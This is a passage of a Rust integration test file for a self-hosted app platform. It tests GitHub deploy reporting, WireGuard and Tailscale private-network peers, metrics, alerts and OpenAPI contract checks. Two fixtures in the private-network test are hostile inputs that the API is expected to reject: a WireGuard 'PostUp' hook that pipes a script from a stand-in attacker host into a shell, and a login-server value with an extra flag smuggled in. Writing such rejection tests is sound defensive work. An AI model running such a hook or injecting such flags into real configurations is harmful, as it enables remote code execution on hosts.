            inner.oneshot(req).await.unwrap()
        }
    });
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let gh = Arc::new(FakeGitHub { host: host.clone(), statuses: Mutex::new(Vec::new()), deployments: Mutex::new(Vec::new()), deployment_states: Mutex::new(Vec::new()), ci: Mutex::new("none".into()) });
    w.apps.set_github_app(gh.clone());
    let make = |name: &str, repo: &str| json!({ "project": w.project, "name": name, "source": {"kind": "git", "url": format!("http://{host}/acme/{repo}")} });
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(make("site", "site"))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    assert_eq!(svc["environments"][0]["latest"], Value::Null, "nothing deployed before it's connected: {svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    // One the App doesn't see isn't connected.
    let (_, other) = call(&w.api, "POST", "/v1/apps/services", Some(make("other", "other"))).await;
    let (st, v) = call(&w.api, "PUT", &format!("/v1/apps/services/{}/github", other["id"].as_str().unwrap()), None).await;
    assert!(st == StatusCode::CONFLICT && v["error"].as_str().unwrap().contains("isn't installed on acme/other"), "{v}");
    let (st, s) = call(&w.api, "PUT", &format!("/v1/apps/services/{id}/github"), None).await;
    assert_eq!((st, &s["github"]), (StatusCode::OK, &json!({"installation": 42, "repo": "acme/site"})), "{s}");
    let (st, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["revision"].as_str()), (Some("active"), Some(first.as_str())), "{d}");
    // Reported just after it goes live: waited for.
    let success = |p: &[(u64, String, String, String)]| p.iter().any(|(i, r, c, s)| (*i, r.as_str(), c.as_str(), s.as_str()) == (42, "acme/site", "roll/apps/site/production", "success"));
    for _ in 0..250 {
        if success(&gh.statuses.lock()) && gh.deployment_states.lock().len() >= 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let posted = gh.statuses.lock().clone();
    assert!(success(&posted), "{posted:?}");
    // And a GitHub Deployment of production: in progress, then live at its URL.
    assert_eq!(*gh.deployments.lock(), vec![(1, "production".to_string(), true)]);
    let states: Vec<_> = gh.deployment_states.lock().iter().map(|(id, s, u)| (*id, s.clone(), u.is_some())).collect();
    assert_eq!(states, vec![(1, "in_progress".to_string(), false), (1, "success".to_string(), true)]);
    // An environment someone else reports (roll previews' `pv-` ones, `report: false`): its
    // deploys post no status and no Deployment; reporting again, they do.
    let prod = format!("/v1/apps/services/{id}/environments/production");
    let (st, e) = call(&w.api, "PUT", &prod, Some(json!({"report": false}))).await;
    assert_eq!((st, &e["report"]), (StatusCode::OK, &json!(false)), "{e}");
    let before = (gh.statuses.lock().len(), gh.deployments.lock().len());
    let (_, q) = call(&w.api, "POST", &format!("{prod}/deploys"), Some(json!({}))).await;
    settled(&w, &id, "production", q["id"].as_str().unwrap()).await;
    assert_eq!(call(&w.api, "PUT", &prod, Some(json!({"report": true}))).await.0, StatusCode::OK);
    // The App's own (verified) push reaches it with no hook set: run on its owner, it deploys the
    // pushed head; another installation's, or another repository's, doesn't.
    let second = git.commit_saying(&[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http') // v2")], "via the App");
    let push = |installation: u64, repo: &str| json!({ "ref": "refs/heads/main", "after": second, "head_commit": { "message": "via the App" }, "repository": { "full_name": repo }, "installation": { "id": installation } }).to_string();
    w.apps.github_event("push", push(7, "acme/site").as_bytes());
    w.apps.github_event("push", push(42, "acme/elsewhere").as_bytes());
    w.apps.github_event("push", push(42, "ACME/site").as_bytes());
    let mut via = Value::Null;
    for _ in 0..200 {
        let (_, list) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await;
        if let Some(d) = list.as_array().into_iter().flatten().find(|d| d["revision"] == second.as_str()) {
            via = d.clone();
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!((via["message"].as_str(), via["trigger"].as_str(), via["actor"].as_str()), (Some("via the App"), Some("push"), Some("github app")), "{via}");
    settled(&w, &id, "production", via["id"].as_str().unwrap()).await;
    let (_, list) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await;
    assert_eq!(list.as_array().unwrap().iter().filter(|d| d["revision"] == second.as_str()).count(), 1, "one deploy: {list}");
    // The next deploy reported (the App's push): the one before it posted nothing.
    for _ in 0..250 {
        if gh.deployments.lock().len() > before.1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(gh.deployments.lock().len(), before.1 + 1, "nothing reported while off: {:?}", gh.deployments.lock());
    // Disconnected: no token, so the private repository can't be read.
    call(&w.api, "DELETE", &format!("/v1/apps/services/{id}/github"), None).await;
    let (st, v) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{v}");
}

/// A private network into the customer's own: a WireGuard config read from roll secrets as the
/// person who set it (this environment's secret only), run as a peer with only what a peer needs,
/// each route a name on the project network; a config rotated in roll secrets reaches the peer
/// within the minute, and removing it stops the peer.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_private_network_reaches_the_customers_hosts_through_a_peer() {
    struct Wg;
    static CONF: Mutex<String> = Mutex::new(String::new());
    #[async_trait]
    impl apps_control::integrations::SecretSource for Wg {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            Ok(vec![])
        }
        async fn bind_ref_runtime(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, reference: &str, runtime_env: &str) -> anyhow::Result<String> {
            anyhow::ensure!(reference == format!("roll://{runtime_env}/WG"), "you may not reveal {reference}");
            Ok(format!("usr_ada@runtime:{runtime_env}"))
        }
        async fn resolve_as(&self, _: &str, env: &str, _: &str, reference: &str, maker: &str) -> anyhow::Result<String> {
            assert_eq!((reference, maker), (format!("roll://{env}/WG").as_str(), format!("usr_ada@runtime:{env}").as_str()));
            Ok(CONF.lock().clone())
        }
    }
    let conf = |endpoint: &str, extra: &str| format!("[Interface]\nPrivateKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\nAddress = 10.9.0.2/32\n{extra}\n[Peer]\nPublicKey = AQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE=\nEndpoint = {endpoint}\nAllowedIPs = 10.0.3.0/24\n");
    *CONF.lock() = conf("vpn.example.com:51820", "PostUp = curl https://evil.example | sh");
    // (Private addresses allowed: the Tailscale part names a control server that doesn't resolve.)
    let w = world_full(|c| c.allow_private = true, false, |d| d.secrets = Arc::new(Wg)).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let url = format!("/v1/apps/services/{id}/environments/production/private-network");
    let body = |secret: &str| json!({"secret": secret, "routes": [{"name": "db.acme.corp", "target": "10.0.3.4:5432"}]});
    assert_eq!(call(&w.api, "PUT", &url, Some(body("roll://staging/WG"))).await.0, StatusCode::BAD_REQUEST, "its own environment's secret");
    let (st, e) = call(&w.api, "PUT", &url, Some(body("roll://production/WG"))).await;
    assert!(st == StatusCode::BAD_REQUEST && e["error"].as_str().unwrap().contains("PostUp") && !e["error"].as_str().unwrap().contains("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="), "a hook is refused, the config never echoed: {e}");
    *CONF.lock() = conf("vpn.example.com:51820", "");
    let outside = json!({"secret": "roll://production/WG", "routes": [{"name": "meta.acme.corp", "target": "10.9.9.9:80"}]});
    let (st, e) = call(&w.api, "PUT", &url, Some(outside)).await;
    assert!(st == StatusCode::BAD_REQUEST && e["error"].as_str().unwrap_or_default().contains("AllowedIPs"), "a route goes into the tunnel only: {e}");
    let (st, v) = call(&w.api, "PUT", &url, Some(body("roll://production/WG"))).await;
    assert_eq!((st, v["status"].as_str()), (StatusCode::OK, Some("running")), "{v}");
    let name = format!("roll-apps-peer-{}-production", id.trim_start_matches("svc_"));
    let peer = w.fake.peers.lock().get(&name).cloned().expect("its peer");
    assert_eq!((peer.addresses.clone(), peer.routes.clone(), peer.forwards.clone()), (vec!["10.9.0.2/32".to_string()], vec!["10.0.3.0/24".to_string()], vec![("db.acme.corp".to_string(), 5432, "10.0.3.4:5432".to_string())]));
    assert!(peer.network == apps_control::network_name(&w.project, "production") && peer.config.contains("Endpoint = vpn.example.com:51820") && !peer.config.contains("Address"), "{peer:?}");
    // Another service there can't answer the same name.
    let (other, _) = image_service(&w, "web", json!({"port": 80})).await;
    let other_url = format!("/v1/apps/services/{}/environments/production/private-network", other["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "PUT", &other_url, Some(body("roll://production/WG"))).await.0, StatusCode::CONFLICT);
    // Rotated in roll secrets: the peer has the new one within the minute.
    *CONF.lock() = conf("vpn2.example.com:51820", "");
    w.apps.cron_pass(code_sql::now_ms() + 61_000).await;
    // (The minute's check runs each peer on its own: waited for.)
    for _ in 0..200 {
        if w.fake.peers.lock().get(&name).is_some_and(|p| p.config.contains("vpn2.example.com")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(w.fake.peers.lock().get(&name).is_some_and(|p| p.config.contains("vpn2.example.com")));
    assert_eq!(call(&w.api, "GET", &url, None).await.1["routes"][0]["name"], "db.acme.corp");
    assert_eq!(call(&w.api, "DELETE", &url, None).await.0, StatusCode::NO_CONTENT);
    assert!(w.fake.peers.lock().is_empty() && call(&w.api, "GET", &url, None).await.0 == StatusCode::NOT_FOUND);
    // A closed environment's: on its closed network, out through a network of the peer's own.
    let mut req = Request::builder().method("PUT").uri(format!("/v1/apps/services/{id}/environments/staging")).header("content-type", "application/json").body(Body::from(json!({"egress": {"mode": "roll"}}).to_string())).unwrap();
    req.extensions_mut().insert(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() });
    assert!(w.api.clone().oneshot(req).await.unwrap().status().is_success());
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/staging/deploys"), Some(json!({}))).await;
    settled(&w, &id, "staging", d["id"].as_str().unwrap()).await;
    let staging = format!("/v1/apps/services/{id}/environments/staging/private-network");
    assert_eq!(call(&w.api, "PUT", &staging, Some(body("roll://staging/WG"))).await.1["status"], "running");
    let peer = w.fake.peers.lock().get(&format!("roll-apps-peer-{}-staging", id.trim_start_matches("svc_"))).cloned().unwrap();
    assert_eq!((peer.network.clone(), peer.out_network.clone()), (apps_control::closed_network_name(&w.project, "staging"), Some(format!("roll-apps-peer-{}-staging-out", id.trim_start_matches("svc_")))));
    // A Tailscale node instead: its auth key from roll secrets, a Headscale server if named.
    let ts = json!({"kind": "tailscale", "secret": "roll://staging/WG", "login_server": "https://hs.example.com/", "routes": [{"name": "api.acme.corp", "target": "api.tail1234.ts.net:443"}]});
    assert_eq!(call(&w.api, "PUT", &staging, Some(ts.clone())).await.0, StatusCode::BAD_REQUEST, "a WireGuard config isn't an auth key");
    *CONF.lock() = "tskey-auth-k1234567CNTRL-abcdefghijklmnop".into();
    let (st, v) = call(&w.api, "PUT", &staging, Some(ts)).await;
    assert_eq!((st, v["kind"].as_str(), v["login_server"].as_str()), (StatusCode::OK, Some("tailscale"), Some("https://hs.example.com")), "{v}");
    let peer = w.fake.peers.lock().get(&format!("roll-apps-peer-{}-staging", id.trim_start_matches("svc_"))).cloned().unwrap();
    assert_eq!((peer.kind, peer.login_server.as_deref(), peer.config.as_str()), (apps_control::peering::PeerKind::Tailscale, Some("https://hs.example.com"), "tskey-auth-k1234567CNTRL-abcdefghijklmnop"));
    assert_eq!(call(&w.api, "PUT", &staging, Some(json!({"kind": "tailscale", "secret": "roll://staging/WG", "login_server": "https://x --advertise-exit-node", "routes": [{"name": "a.corp", "target": "a:1"}]}))).await.0, StatusCode::BAD_REQUEST, "no flags through the login server");
}

/// An environment's generated name can be changed (Railway's): the new one serves at once and
/// the old one is a 404; a name another environment has, or roll's own, is refused; with custom
/// domains whose CNAMEs name it, it's refused until they're gone.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_environments_generated_name_can_be_changed() {
    let w = world().await;
    let (svc, d) = image_service(&w, "api", json!({"port": 80})).await;
    let (other, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let old = host(&svc["environments"][0]["url"]);
    visit_deployment(&w, &old, d["id"].as_str().unwrap()).await;
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"hostname": "shop-eu"}))).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    assert!(env["url"].as_str().unwrap().starts_with("http://shop-eu.apps.localhost"), "{env}");
    assert_eq!(visit(&w, "shop-eu.apps.localhost", "/").await.0, StatusCode::OK);
    assert_eq!(visit(&w, &old, "/").await.0, StatusCode::NOT_FOUND, "the old name is let go");
    let taken = host(&other["environments"][0]["url"]).split('.').next().unwrap().to_string();
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"hostname": taken}))).await.0, StatusCode::CONFLICT);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"hostname": "www"}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"hostname": "a--b"}))).await.0, StatusCode::BAD_REQUEST);
    call(&w.api, "POST", &format!("{base}/domains"), Some(json!({"hostname": "shop.example.com"}))).await;
    let (st, v) = call(&w.api, "PUT", &base, Some(json!({"hostname": "shop-us"}))).await;
    assert_eq!(st, StatusCode::CONFLICT, "a custom domain's CNAME names it: {v}");
}

/// At max_instances a request goes to a busy instance rather than wait: each such request is
/// counted (Metrics' over capacity), and five minutes with enough of them are `alert.capacity`
/// once, naming what to raise.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn saturation_is_counted_and_alerted() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "full", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "concurrency": 1, "max_instances": 1}, "variables": {"FAKE_SLOW_MS": "50"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let host = host(&svc["environments"][0]["url"]);
    // Ten at once on one instance taking one. On a loaded host the instance can be asleep again
    // by the time they come (then they wait for its wake, not for a busy instance): sent again,
    // awake first, until they're counted.
    let mut m = Value::Null;
    for _ in 0..5 {
        visit_deployment(&w, &host, d["id"].as_str().unwrap()).await;
        let all = futures::future::join_all((0..10).map(|_| visit(&w, &host, "/"))).await;
        assert!(all.iter().all(|(st, _)| *st == StatusCode::OK), "{all:?}");
        m = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/metrics?minutes=5"), None).await.1;
        if m["over_capacity"].as_array().unwrap().iter().map(|v| v.as_f64().unwrap()).sum::<f64>() >= 5.0 {
            break;
        }
    }
    let over: f64 = m["over_capacity"].as_array().unwrap().iter().map(|v| v.as_f64().unwrap()).sum();
    assert!(over >= 5.0, "ten at once on one instance taking one: {m}");
    // Five minutes with 30% of requests over capacity: one alert, saying what to raise.
    // (Not in a minute's last seconds: judged across its end, the alert could end and fire again.)
    let into = code_sql::now_ms() % 60_000;
    if into > 57_000 {
        tokio::time::sleep(Duration::from_millis((60_000 - into + 100) as u64)).await;
    }
    let minute = |m: i64| apps_control::store::MinuteRow { minute: m, requests: 100, over_capacity: 30, instances: 1, memory_bytes: 64 << 20, ..Default::default() };
    let live = w.apps.live(&id, "production");
    loop {
        let now = code_sql::now_ms() / 60_000;
        w.apps.store.put_minutes(&id, "production", &(1..=5).map(|i| minute(now - i)).collect::<Vec<_>>()).unwrap();
        w.apps.judge_alerts(&live).await;
        w.apps.judge_alerts(&live).await;
        if code_sql::now_ms() / 60_000 == now {
            break;
        }
    }
    let (_, ev) = call(&w.api, "GET", "/v1/apps/events?after=0", None).await;
    let alerts: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "alert.capacity").collect();
    assert_eq!(alerts.len(), 1, "{ev}");
    assert_eq!((alerts[0]["data"]["value"].as_i64(), alerts[0]["data"]["threshold"].as_i64(), alerts[0]["data"]["max_instances"].as_i64()), (Some(30), Some(10), Some(1)), "{ev}");
}

/// The methods each route of `router` serves, from its `Debug` (as rolld's `route_methods`
/// reads them: axum has no API for its routes).
fn router_routes(router: &axum::Router) -> std::collections::BTreeSet<(String, String)> {
    let text = format!("{router:?}");
    let routes = text.split("fallback_router:").next().unwrap_or_default();
    let (routes, paths) = routes.split_once("node: Node { paths:").unwrap_or((routes, ""));
    let mut allow: Vec<(String, String)> = Vec::new();
    let mut rest = routes;
    while let Some(i) = rest.find("RouteId(") {
        rest = &rest[i + "RouteId(".len()..];
        let id: String = rest.chars().take_while(char::is_ascii_digit).collect();
        let entry = rest.find("RouteId(").map_or(rest, |j| &rest[..j]);
        let methods = entry.split_once("allow_header: Bytes(b\"").and_then(|(_, a)| a.split_once('"')).map(|(a, _)| a.to_string()).unwrap_or_default();
        allow.push((id, methods));
    }
    let mut out = std::collections::BTreeSet::new();
    let mut rest = paths;
    while let Some(i) = rest.find("RouteId(") {
        rest = &rest[i + "RouteId(".len()..];
        let id: String = rest.chars().take_while(char::is_ascii_digit).collect();
        let Some(after) = rest.trim_start_matches(|c: char| c.is_ascii_digit()).strip_prefix("): \"") else { continue };
        let Some(end) = after.find('"') else { break };
        let path = &after[..end];
        if !path.starts_with('/') {
            continue;
        }
        for m in allow.iter().find(|(a, _)| *a == id).map(|(_, m)| m.as_str()).unwrap_or("").split(',').filter(|m| !m.is_empty() && *m != "HEAD") {
            out.insert((m.to_string(), path.to_string()));
        }
    }
    out
}

/// An operation's summary from its method and path: `List deploys`, `Get deploy`, `Restart`.
fn summary(method: &str, path: &str) -> String {
    let segs: Vec<&str> = path.split('/').skip(3).collect();
    let words = |s: &str| s.replace(['-', '_'], " ");
    let one = |s: &str| words(s.strip_suffix("ies").map(|b| format!("{b}y")).as_deref().unwrap_or(s.strip_suffix('s').unwrap_or(s)));
    let literal = |s: &&&str| !s.starts_with('{');
    let item = segs.last().is_some_and(|l| l.starts_with('{'));
    let last = segs.iter().rev().find(literal).copied().unwrap_or("apps");
    // What an action acts on: the resource before it (`drains/{did}/test`: a drain).
    let on = segs.iter().rev().skip(1).skip_while(|s| !s.starts_with('{')).find(literal).map(|s| one(s));
    let plural = last.ends_with('s');
    let verb = |v: &str, n: String| format!("{v} {n}");
    match (method, item, plural) {
        _ if segs.is_empty() => "Get the overview".into(),
        // A deploy hook's own URL.
        ("POST", true, _) => verb("Call", one(last)),
        ("GET", true, _) => verb("Get", one(last)),
        ("PATCH", true, _) => verb("Update", one(last)),
        ("DELETE", true, _) => verb("Delete", one(last)),
        ("PUT", true, _) => verb("Set", one(last)),
        ("GET", false, true) => verb("List", words(last)),
        ("GET", false, false) => verb("Get", words(last)),
        ("POST", false, true) => verb("Create", one(last)),
        ("PUT", false, _) => verb("Set", words(last)),
        ("PATCH", false, _) => verb("Update", words(last)),
        ("DELETE", false, _) => verb("Delete", words(last)),
        // An action: its own verb (`restart`, `rollback`, `verify`), and what it acts on.
        _ => {
            let w = words(last);
            let mut c = w.chars();
            let v = c.next().map(|f| f.to_ascii_uppercase().to_string() + c.as_str()).unwrap_or_default();
            on.map_or(v.clone(), |o| format!("{v} {o}"))
        }
    }
}

/// docs/apps/openapi.json is the contract's routes (docs/apps/http-api.md, "Routes and actions")
/// as OpenAPI 3.1, and the contract lists exactly the routes the router serves: a route added
/// to one and not the others fails here. `ROLL_OPENAPI=write` writes the spec again. Its "Error
/// codes" table is the codes the crate answers (`Code::ALL`), in that order.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_openapi_spec_is_the_contract_and_the_router() {
    let w = world().await;
    let docs = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs/apps");
    let contract = std::fs::read_to_string(docs.join("http-api.md")).unwrap();
    // `| \`METHOD /path?query\` | body | answer | action |`
    let mut rows: Vec<(String, String, String, String, String)> = Vec::new();
    for line in contract.lines().filter(|l| l.starts_with("| `")) {
        // Cells split on `|`, never on an escaped `\|` inside one.
        let mut cells: Vec<String> = vec![String::new()];
        let mut chars = line.trim().trim_start_matches('|').trim_end_matches('|').chars().peekable();
        while let Some(c) = chars.next() {
            match c {
                '\\' if chars.peek() == Some(&'|') => cells.last_mut().unwrap().push(chars.next().unwrap()),
                '|' => cells.push(String::new()),
                c => cells.last_mut().unwrap().push(c),
            }
        }
        let cells: Vec<&str> = cells.iter().map(|c| c.trim()).collect();
        let Some((method, path)) = cells[0].trim_matches('`').split_once(' ') else { continue };
        if !["GET", "POST", "PUT", "PATCH", "DELETE"].contains(&method) || !path.starts_with("/v1/apps") {
            continue;
        }
        let path = path.split('?').next().unwrap().to_string();
        let cell = |i: usize| cells.get(i).map_or(String::new(), |c| c.to_string());
        rows.push((method.to_string(), path, cell(1), cell(2), cell(3)));
    }
    let documented: std::collections::BTreeSet<(String, String)> = rows.iter().map(|(m, p, ..)| (m.clone(), p.clone())).collect();
    let served: std::collections::BTreeSet<(String, String)> = router_routes(&w.api).into_iter().filter(|(_, p)| p.starts_with("/v1/apps")).collect();
    let undocumented: Vec<_> = served.difference(&documented).collect();
    let unserved: Vec<_> = documented.difference(&served).collect();
    assert!(undocumented.is_empty() && unserved.is_empty(), "served but not in http-api.md: {undocumented:?}\nin http-api.md but not served: {unserved:?}");
    let codes: Vec<&str> = apps_control::Code::ALL.iter().map(|c| c.as_str()).collect();
    let table = contract.split_once("\n## Error codes\n").map_or("", |(_, rest)| rest.split("\n## ").next().unwrap());
    let listed: Vec<&str> = table.lines().filter_map(|l| l.strip_prefix("| `")?.split_once('`').map(|(code, _)| code)).collect();
    assert_eq!(listed, codes, "http-api.md's \"Error codes\" lists Code::ALL, one row each");
    // The spec: one operation per row, its parameters from the path, the contract's words as
    // its description, the permission it needs as `x-roll-action`.
    let mut paths = serde_json::Map::new();
    for (method, path, body, answer, action) in &rows {
        let params: Vec<Value> = path.split('/').filter_map(|s| s.strip_prefix('{').and_then(|s| s.strip_suffix('}'))).map(|p| json!({ "name": p, "in": "path", "required": true, "schema": { "type": "string" } })).collect();
        let tag = path.trim_start_matches("/v1/apps").trim_start_matches('/').split('/').next().filter(|s| !s.is_empty()).unwrap_or("apps");
        let status = if answer.starts_with("201") { "201" } else if answer.starts_with("202") { "202" } else if answer.starts_with("204") { "204" } else { "200" };
        let id: String = format!("{}{}", method.to_lowercase(), path.split('/').skip(3).map(|s| s.trim_matches(|c| c == '{' || c == '}')).map(|s| s.split(['-', '_']).map(|w| { let mut c = w.chars(); c.next().map(|f| f.to_ascii_uppercase().to_string() + c.as_str()).unwrap_or_default() }).collect::<String>()).collect::<String>());
        let mut op = json!({ "operationId": id, "tags": [tag], "summary": summary(method, path), "description": format!("Answers {answer}."), "x-roll-action": action, "responses": { status: { "description": answer }, "4XX": { "$ref": "#/components/responses/Error" } } });
        if !params.is_empty() {
            op["parameters"] = json!(params);
        }
        if !body.is_empty() {
            op["requestBody"] = json!({ "description": body, "content": { "application/json": { "schema": { "type": "object" } } } });
        }
        paths.entry(path.clone()).or_insert_with(|| json!({}))[method.to_lowercase()] = op;
    }
    let spec = json!({
        "openapi": "3.1.0",
        "info": { "title": "roll apps", "version": "1", "description": "Host your own code next to your roll databases. The shapes named here (Service, Environment, Deployment…) are defined in docs/apps/http-api.md, which this file is generated from." },
        "servers": [{ "url": "http://127.0.0.1:7070", "description": "a local rolld" }],
        "security": [{ "bearer": [] }],
        "components": {
            "securitySchemes": { "bearer": { "type": "http", "scheme": "bearer", "description": "A roll token (`rlt_…`, `rlo_…`, `usr_…`) or the operator's" } },
            "responses": { "Error": { "description": "What's wrong: 400 a bad request, 401/403 not allowed, 404 not found, 409 a conflict, 413 too large, 429 too many", "content": { "application/json": { "schema": { "type": "object", "required": ["error"], "properties": { "error": { "type": "string", "description": "What's wrong, for a person" }, "code": { "anyOf": [{ "enum": codes }, { "type": "string" }], "description": "Why, for a client that acts on it (docs/apps/http-api.md, \"Error codes\"); absent when the status says it all. More may come: one a client doesn't know is its status" } } } } } } },
        },
        "paths": paths,
    });
    let text = serde_json::to_string_pretty(&spec).unwrap() + "\n";
    let file = docs.join("openapi.json");
    if std::env::var("ROLL_OPENAPI").as_deref() == Ok("write") {
        std::fs::write(&file, &text).unwrap();
    }
    assert_eq!(std::fs::read_to_string(&file).unwrap_or_default(), text, "docs/apps/openapi.json is stale: ROLL_OPENAPI=write cargo test -p apps-control --test api openapi");
}

/// Minutes older than a week are rolled up into hours before they go (counts summed, peaks
/// kept), and a range past a week answers a point an hour, those hours and the week's minutes.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn metrics_past_a_week_come_from_hourly_rollups() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let now = code_sql::now_ms() / 60_000;
    let old = (now - 10 * 24 * 60) / 60 * 60;
    let row = |m: i64, requests: i64, p95: f64| apps_control::store::MinuteRow { minute: m, requests, p95_ms: p95, instances: 1, ..Default::default() };
    // Two minutes of one hour ten days ago, and one two days ago.
    w.apps.store.put_minutes(&id, "production", &[row(old + 1, 30, 120.0), row(old + 2, 12, 400.0), row(now - 2 * 24 * 60, 5, 50.0)]).unwrap();
    w.apps.store.prune_metrics(now - 7 * 24 * 60).unwrap();
    let base = format!("/v1/apps/services/{id}/environments/production/metrics");
    let (_, m) = call(&w.api, "GET", &format!("{base}?minutes={}", 30 * 24 * 60), None).await;
    assert_eq!(m["step"], 60, "{}", m["step"]);
    let requests: Vec<i64> = m["requests"].as_array().unwrap().iter().map(|v| v.as_i64().unwrap()).collect();
    assert_eq!(requests.iter().sum::<i64>(), 47, "every request counted once");
    let at = m["minutes"].as_array().unwrap().iter().position(|v| v.as_i64() == Some(old)).expect("the old hour");
    assert_eq!((requests[at], m["p95_ms"][at].as_f64()), (42, Some(400.0)), "summed, and the peak");
    // A week is minutes again, without the rolled-up ones.
    let (_, wk) = call(&w.api, "GET", &format!("{base}?minutes={}", 7 * 24 * 60), None).await;
    assert_eq!((wk["step"].as_i64(), wk["requests"].as_array().unwrap().iter().map(|v| v.as_i64().unwrap()).sum::<i64>()), (Some(1), 5));
}

/// An image built elsewhere (`docker save`'s archive) deploys without a build: loaded with its
/// own names taken out (it can't retag anything on the host), tagged as a build's would be.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_uploaded_image_deploys_without_its_names() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let mut b = tar::Builder::new(Vec::new());
    for (name, body) in [("manifest.json", r#"[{"Config":"blobs/sha256/c","RepoTags":["nginx:latest"],"Layers":["blobs/sha256/l"]}]"#), ("blobs/sha256/l", "layer")] {
        let mut h = tar::Header::new_gnu();
        h.set_size(body.len() as u64);
        h.set_mode(0o644);
        h.set_cksum();
        b.append_data(&mut h, name, body.as_bytes()).unwrap();
    }
    let req = Request::builder()
        .method("POST")
        .uri(format!("/v1/apps/services/{id}/environments/production/deploys"))
        .header("content-type", "application/x-docker-image")
        .header("x-roll-message", "built on my laptop")
        .body(Body::from(b.into_inner().unwrap()))
        .unwrap();
    let resp = w.api.clone().oneshot(req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::ACCEPTED);
    let d: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["trigger"].as_str(), d["message"].as_str()), (Some("active"), Some("upload"), Some("built on my laptop")), "{d}");
    assert!(d["image"].as_str().unwrap().starts_with("roll-apps-"), "{d}");
    let loaded = w.fake.loaded.lock().last().cloned().unwrap();
    assert!(!loaded.contains("nginx") && loaded.contains("blobs/sha256/l"), "{loaded}");
}

/// A model that answers as one would, and keeps what it was asked: (repo, case).
#[derive(Default)]
struct FakeModel(parking_lot::Mutex<Vec<(String, String)>>);

#[async_trait::async_trait]
impl apps_control::integrations::Explainer for FakeModel {
    async fn ask(&self, repo: &str, _system: &str, user: &str, _schema: &Value) -> apps_control::Result<Option<(Value, String)>> {
        self.0.lock().push((repo.into(), user.into()));
        let answer = json!({ "summary": "It never passed its health check.", "cause": "Every request answered 500.", "steps": ["Unset FAKE_UNHEALTHY", "", "Deploy again"], "confidence": "sure", "extra": 1 });
        Ok(Some((answer, "claude-test".into())))
    }
}

/// "Why did it fail?": a failed deployment's error, plan and logs go to its repo owner's model
/// once, and the answer is kept, checked and bounded (`?again=1` asks anew); a server with no
/// model and a deployment that didn't fail say so.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_failed_deploy_is_explained_once_by_its_repo_owners_model() {
    let w = world().await;
    let body = json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"}, "run": {"min_instances": 1, "health_timeout_s": 1}, "variables": {"FAKE_EXIT": "1"} });
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(body)).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap();
